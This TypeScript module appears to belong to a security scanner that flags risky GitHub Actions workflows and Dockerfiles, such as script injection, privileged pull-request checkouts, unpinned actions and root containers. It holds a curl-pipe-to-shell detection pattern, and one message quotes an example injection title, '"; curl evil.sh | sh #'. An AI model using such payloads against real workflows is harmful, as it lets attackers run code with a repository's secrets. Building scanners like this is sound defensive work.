import { isSensitiveName, isSigningSecretName, normalizeName, redact } from "../secrets/detect";
import { Finding, Severity, VulnerabilityType } from "../types";

/**
 * GitHub Actions workflows and Dockerfiles: the pipeline that builds and ships the app is part of its attack surface.
 * Both are read line by line (no YAML parser): the patterns below are about single keys and the text of `run:` blocks.
 */

function make(
  rule: VulnerabilityType,
  severity: Severity,
  confidence: Finding["confidence"],
  message: string,
  file: string,
  line: number,
  lineText: string,
  source = "(setting)",
): Finding {
  return {
    ruleId: rule,
    severity,
    confidence,
    message,
    location: { file, startLine: line, startColumn: 1, endLine: line, endColumn: lineText.trimEnd().length + 1 },
    sourceSnippet: source,
    sinkSnippet: lineText.trim().slice(0, 160),
  };
}

const indentOf = (line: string): number => /^\s*/.exec(line)?.[0].length ?? 0;

// ---- GitHub Actions ------------------------------------------------------------

export const WORKFLOW_FILE = /^[^/\\]+\.ya?ml$/i;

// Text that whoever opens an issue or a pull request (or names a branch) chooses freely.
const ATTACKER_TEXT =
  /\bgithub\.(?:head_ref|event\.(?:issue\.(?:title|body)|pull_request\.(?:title|body|head\.(?:ref|label)|head\.repo\.(?:default_branch|description|homepage))|comment\.body|review\.body|review_comment\.body|discussion\.(?:title|body)|pages\.[\w*]+\.page_name|commits\.[\w*]+\.(?:message|author\.(?:email|name))|head_commit\.(?:message|author\.(?:email|name))|workflow_run\.(?:head_branch|head_commit\.(?:message|author\.(?:email|name))|display_title)))\b/;
// Triggers that run in the base repository, with its secrets and a write token, for events outsiders can cause.
// Events an outsider can cause, and with them text they choose.
const OUTSIDER_TRIGGER = /\b(?:pull_request|pull_request_target|pull_request_review|pull_request_review_comment|issues|issue_comment|discussion|discussion_comment|workflow_run)\b/;
const PRIVILEGED_TRIGGER = /\b(?:pull_request_target|workflow_run|issue_comment|issues|discussion|discussion_comment|pull_request_review_comment)\b/;
const PR_HEAD_REF = /\$\{\{\s*(?:github\.event\.pull_request\.head\.(?:sha|ref)|github\.head_ref|github\.event\.workflow_run\.head_(?:sha|branch)|format\([^}]*refs\/pull)/;
const PIPE_TO_SHELL = /\b(?:curl|wget)\b[^|\n]*\|\s*(?:sudo\s+)?(?:ba|z|da)?sh\b/;
const SECURITY_STEP = /semgrep|trivy|codeql|snyk|zap|gitleaks|trufflehog|bandit|gosec|security-hub|npm audit|pip-audit|dependency-check|osv-scanner|grype/i;
const PINNED = /@[0-9a-f]{40}$/;
const TRUSTED_OWNER = /^(?:actions|github)\//;

/** The `on:` block of a workflow, as text. */
function triggers(lines: string[]): string {
  const start = lines.findIndex((l) => /^["']?on["']?\s*:/.test(l));
  if (start < 0) return "";
  const block = [lines[start] as string];
  for (let i = start + 1; i < lines.length && (/^\s/.test(lines[i] as string) || (lines[i] as string).trim() === ""); i++) block.push(lines[i] as string);
  return block.join("\n");
}

/** `run: |` / `script: |` blocks (and single-line ones), with the line each starts on. */
function scriptBlocks(lines: string[], key: "run" | "script"): Array<{ line: number; text: string; lines: string[] }> {
  const blocks: Array<{ line: number; text: string; lines: string[] }> = [];
  const re = new RegExp(`^(\\s*)(?:-\\s+)?${key}\\s*:\\s*(.*)$`);
  for (let i = 0; i < lines.length; i++) {
    const m = re.exec(lines[i] as string);
    if (!m) continue;
    const value = (m[2] as string).trim();
    const body: string[] = [];
    if (/^[|>][-+0-9]*\s*(?:#.*)?$/.test(value)) {
      const keyIndent = indentOf(lines[i] as string) + ((lines[i] as string).trimStart().startsWith("-") ? 2 : 0);
      for (let j = i + 1; j < lines.length; j++) {
        const next = lines[j] as string;
        if (next.trim() !== "" && indentOf(next) <= keyIndent) break;
        body.push(next);
      }
    } else {
      body.push(value);
    }
    blocks.push({ line: i + 1, text: body.join("\n"), lines: body });
  }
  return blocks;
}

export function analyzeWorkflow(text: string, file: string): Finding[] {
  const lines = text.split(/\r?\n/);
  const findings: Finding[] = [];
  const on = triggers(lines);
  const privileged = PRIVILEGED_TRIGGER.test(on);
  const trigger = PRIVILEGED_TRIGGER.exec(on)?.[0];
  // Pull request and issue text only exists for those events; a reusable workflow gets whatever its caller was triggered by.
  const outsiderEvent = OUTSIDER_TRIGGER.test(on);
  const reusableOnly = !outsiderEvent && /\bworkflow_call\b/.test(on);

  // 1. Script injection: attacker-chosen text expanded straight into a shell or a JavaScript snippet.
  for (const key of ["run", "script"] as const) {
    for (const block of scriptBlocks(lines, key)) {
      block.lines.forEach((bodyLine, offset) => {
        for (const m of bodyLine.matchAll(/\$\{\{\s*([^}]*?)\s*\}\}/g)) {
          const expression = m[1] as string;
          const source = ATTACKER_TEXT.exec(expression)?.[0];
          if (!source || (!outsiderEvent && !reusableOnly)) continue;
          const line = block.lines.length === 1 && lines[block.line - 1]?.includes(bodyLine) ? block.line : block.line + offset + 1;
          findings.push(
            make(
              "insecure-ci-workflow",
              privileged ? "critical" : reusableOnly ? "medium" : "high",
              reusableOnly ? "low" : "high",
              `\${{ ${source} }} is pasted into the ${key === "run" ? "shell script" : "github-script code"} before it runs, and whoever opens the issue or pull request ` +
                `chooses that text: a title like \`"; curl evil.sh | sh #\` runs their commands in your workflow` +
                `${privileged ? `, which (${trigger}) has your secrets and a write token` : ""}` +
                `${reusableOnly ? " (this reusable workflow gets that text when a workflow triggered by a pull request or issue calls it)" : ""}. ` +
                `Pass it through env: (env: TITLE: \${{ ${source} }}) and use "$TITLE" in the script.`,
              file,
              line,
              lines[line - 1] ?? bodyLine,
              source,
            ),
          );
        }
      });
    }
  }

  // 2. "Pwn request": a privileged trigger that checks out and runs the pull request's own code.
  if (/\b(?:pull_request_target|workflow_run)\b/.test(on)) {
    lines.forEach((raw, i) => {
      // `ref: ...` under `with:`, or the flow form `with: { ref: ... }`
      if (!/(?:^\s*|[{,]\s*)ref\s*:/.test(raw) || !PR_HEAD_REF.test(raw)) return;
      const window = lines.slice(Math.max(0, i - 6), i + 1).join("\n");
      if (!/actions\/checkout@/.test(window)) return;
      findings.push(
        make(
          "insecure-ci-workflow",
          "critical",
          "medium",
          `This workflow runs on ${/pull_request_target/.test(on) ? "pull_request_target" : "workflow_run"}, which has your secrets and a write token, and checks out the ` +
            "pull request's own code: any later step that builds, installs or tests it (npm install runs its scripts) runs the stranger's code with those " +
            "secrets. Use the pull_request trigger for anything that touches the pull request's code; keep pull_request_target for labelling and comments.",
          file,
          i + 1,
          raw,
        ),
      );
    });
  }

  lines.forEach((raw, i) => {
    // 3. Every permission for the token.
    if (/^\s*permissions\s*:\s*write-all\s*(?:#.*)?$/.test(raw)) {
      findings.push(
        make("insecure-ci-workflow", "medium", "high", "permissions: write-all gives every step a token that can push code, change releases and edit issues. List only what the job needs (permissions: contents: read).", file, i + 1, raw),
      );
    }
    // 4. Third-party actions on a movable tag or branch.
    const uses = /^\s*(?:-\s+)?uses\s*:\s*["']?([^\s"'#]+)/.exec(raw)?.[1];
    if (uses && !uses.startsWith("./") && !uses.startsWith("docker://") && uses.includes("@") && !TRUSTED_OWNER.test(uses) && !PINNED.test(uses)) {
      const branch = /@(?:main|master|dev|develop|latest)$/.test(uses);
      findings.push(
        make(
          "insecure-ci-workflow",
          branch ? "medium" : "low",
          branch ? "high" : "medium",
          `${uses} is a third-party action pinned to ${branch ? "a branch" : "a tag"}, which its owner (or whoever takes over the account) can move to new code at any time: ` +
            "that code then runs with this job's token and secrets (it happened to tj-actions/changed-files in 2025). Pin it to a full commit SHA (uses: owner/action@<40-char sha> # v1.2.3).",
          file,
          i + 1,
          raw,
        ),
      );
    }
    // 5. A security check that can never fail the build.
    if (/^\s*continue-on-error\s*:\s*true\b/.test(raw)) {
      let start = i;
      while (start > 0 && !/^\s*-\s/.test(lines[start] as string) && i - start < 12) start--;
      const step = lines.slice(start, i + 1).join("\n");
      if (SECURITY_STEP.test(step)) {
        findings.push(
          make(
            "insecure-ci-workflow",
            "low",
            "medium",
            "This security check has continue-on-error: true, so whatever it finds, the build stays green and nobody has to look. Let it fail (or fail only on high/critical findings).",
            file,
            i + 1,
            raw,
          ),
        );
      }
    }
  });

  // 6. Downloaded scripts run as they are.
  for (const block of scriptBlocks(lines, "run")) {
    block.lines.forEach((bodyLine, offset) => {
      if (!PIPE_TO_SHELL.test(bodyLine)) return;
      const line = block.lines.length === 1 && lines[block.line - 1]?.includes(bodyLine) ? block.line : block.line + offset + 1;
      findings.push(
        make(
          "insecure-ci-workflow",
          "medium",
          "medium",
          "A script is downloaded and piped straight into a shell, with this job's token and secrets: whoever controls that URL (or its server) controls your build. " +
            "Download it to a file, check its checksum, then run it, or use a pinned action instead.",
          file,
          line,
          lines[line - 1] ?? bodyLine,
        ),
      );
    });
  }

  return findings.sort((a, b) => a.location.startLine - b.location.startLine);
}

// ---- Dockerfile ----------------------------------------------------------------

export const DOCKERFILE = /^(?:Dockerfile|Containerfile)(?:\.[\w.-]+)?$|\.(?:Dockerfile|Containerfile)$/i;
// Dockerfile.dev, test.Dockerfile: images for one developer's machine or CI
export const LOCAL_DOCKERFILE = /(?:^|[.-])(?:dev|development|local|test|testing|ci|e2e|devcontainer)(?:[.-]|$)/i;
// Base images that already run as a non-root user.
const NON_ROOT_BASE = /nonroot|distroless\/[\w-]+:[\w.-]*nonroot|^cgr\.dev\/|chainguard|^gcr\.io\/distroless\/.*:nonroot/i;
// Official images whose entrypoint switches to their own user before the service starts.
const DROPS_PRIVILEGES_BASE = /^(?:docker\.io\/)?(?:library\/)?(?:postgres|postgis\/postgis|mysql|mariadb|mongo|redis|valkey\/valkey|rabbitmq|memcached|elasticsearch|opensearchproject\/opensearch|grafana\/grafana|keycloak\/keycloak|quay\.io\/keycloak\/keycloak)(?::|@|$)/i;
// Web servers whose master process stays root while the workers that handle requests run as an unprivileged user.
const ROOT_MASTER_SERVER = /^(?:[\w.-]+\/)?(?:nginx|caddy|httpd|haproxy|traefik)(?::|@|$)|^php:[\w.-]*apache/i;
// gosu / su-exec / setpriv in the image: the entrypoint steps down from root before starting the app.
const STEP_DOWN = /\b(?:gosu|su-exec|setpriv|runuser|chpst|s6-setuidgid)\b/;

interface Instruction {
  line: number;
  keyword: string;
  args: string;
  raw: string;
}

/** Instructions with their continuation lines joined, and the line each starts on. */
function instructions(lines: string[]): Instruction[] {
  const result: Instruction[] = [];
  for (let i = 0; i < lines.length; i++) {
    const first = lines[i] as string;
    if (/^\s*(?:#|$)/.test(first)) continue;
    let text = first;
    const start = i;
    while (/\\\s*$/.test(text) && i + 1 < lines.length) text = text.replace(/\\\s*$/, " ") + (lines[++i] as string);
    const m = /^\s*([A-Za-z]+)\s+([\s\S]*)$/.exec(text);
    if (m) result.push({ line: start + 1, keyword: (m[1] as string).toUpperCase(), args: (m[2] as string).trim(), raw: first });
  }
  return result;
}

export function analyzeDockerfile(text: string, file: string): Finding[] {
  const lines = text.split(/\r?\n/);
  const all = instructions(lines);
  const findings: Finding[] = [];
  const stages: string[] = [];

  for (const ins of all) {
    if (ins.keyword === "FROM") {
      const parts = ins.args.replace(/--platform=\S+\s+/, "").split(/\s+/);
      const image = parts[0] ?? "";
      const alias = /^as$/i.test(parts[1] ?? "") ? parts[2] : undefined;
      const isStage = stages.includes(image.toLowerCase());
      if (alias) stages.push(alias.toLowerCase());
      if (isStage || image === "scratch" || image.includes("$")) continue;
      const tag = /^[^@]*?(?::([\w.-]+))?(?:@sha256:[0-9a-f]+)?$/.exec(image.replace(/^[^/]+\.[^/]+(?::\d+)?\//, ""))?.[1];
      if (!image.includes("@sha256:") && (tag === undefined || tag === "latest")) {
        findings.push(
          make(
            "insecure-container",
            "low",
            "high",
            `The base image ${image} has ${tag ? "the tag latest" : "no tag"}, so every build may pull a different image (new bugs, or a compromised one) without anyone noticing. Pin a version (node:22.11-slim), ideally with its @sha256: digest.`,
            file,
            ins.line,
            ins.raw,
          ),
        );
      }
    }
    // Secrets baked into the image: every layer is readable by whoever can pull it (`docker history`).
    if (ins.keyword === "ENV" || ins.keyword === "ARG") {
      for (const m of ins.args.matchAll(/([A-Za-z_][\w]*)=("[^"]*"|'[^']*'|\S+)/g)) {
        const name = m[1] as string;
        const value = (m[2] as string).replace(/^["']|["']$/g, "");
        const normalized = normalizeName(name);
        if (value === "" || value.startsWith("$") || !(isSigningSecretName(normalized) || isSensitiveName(normalized))) continue;
        findings.push(
          make(
            "hardcoded-secret",
            "high",
            "high",
            `${ins.keyword} ${name} puts a secret (${redact(value)}) into the image: anyone who can pull it reads it with docker history, and it stays in every copy. ` +
              "Pass it at run time (docker run -e, the platform's secret settings) or with a BuildKit secret mount (RUN --mount=type=secret), and rotate this value.",
            file,
            ins.line,
            ins.raw.split(value).join("<redacted>"),
            redact(value),
          ),
        );
      }
    }
    if (ins.keyword === "RUN" && PIPE_TO_SHELL.test(ins.args)) {
      findings.push(
        make(
          "insecure-container",
          "low",
          "medium",
          "A script is downloaded and piped straight into a shell while the image is built: whoever controls that URL decides what goes into your image. Download it, check its checksum, then run it.",
          file,
          ins.line,
          ins.raw,
        ),
      );
    }
  }

  // The final stage decides who the app runs as.
  // Each stage: its base, its alias, and the last USER it sets. `FROM base AS production` inherits base's user.
  const froms = all.map((ins, index) => ({ ins, index })).filter(({ ins }) => ins.keyword === "FROM");
  const stageInfo = froms.map(({ ins, index }, n) => {
    const parts = ins.args.replace(/--platform=\S+\s+/, "").split(/\s+/);
    const end = froms[n + 1]?.index ?? all.length;
    const users = all.slice(index + 1, end).filter((u) => u.keyword === "USER");
    return { base: parts[0] ?? "", alias: /^as$/i.test(parts[1] ?? "") ? (parts[2] ?? "").toLowerCase() : undefined, user: users[users.length - 1] };
  });
  const resolve = (n: number, depth = 0): { image: string; user?: Instruction } => {
    const stage = stageInfo[n] as (typeof stageInfo)[number];
    const parent = stageInfo.findIndex((s, i) => i < n && s.alias === stage.base.toLowerCase());
    if (parent < 0 || depth > 10) return { image: stage.base, user: stage.user };
    const inherited = resolve(parent, depth + 1);
    return { image: inherited.image, user: stage.user ?? inherited.user };
  };
  if (stageInfo.length > 0 && !STEP_DOWN.test(text)) {
    const { image: base, user } = resolve(stageInfo.length - 1);
    const lastUser = user?.args.split(":")[0];
    const runsAsRoot =
      lastUser === undefined ? !NON_ROOT_BASE.test(base) && !DROPS_PRIVILEGES_BASE.test(base) && base !== "scratch" : /^(?:root|0)$/.test(lastUser);
    if (runsAsRoot) {
      const at = user ?? (froms[froms.length - 1]?.ins as Instruction);
      const rootMaster = lastUser === undefined && ROOT_MASTER_SERVER.test(base);
      findings.push(
        make(
          "insecure-container",
          rootMaster ? "low" : "medium",
          lastUser === undefined ? "medium" : "high",
          `The app in this image runs as root${lastUser === undefined ? " (the final stage has no USER instruction)" : ""}: a bug that lets an attacker run code gives them root in the container, ` +
            "which makes escaping it or tampering with mounted files much easier. Add a user and switch to it: RUN useradd --system --uid 10001 app, then USER app.",
          file,
          at.line,
          at.raw,
        ),
      );
    }
  }
  return findings.sort((a, b) => a.location.startLine - b.location.startLine);
}
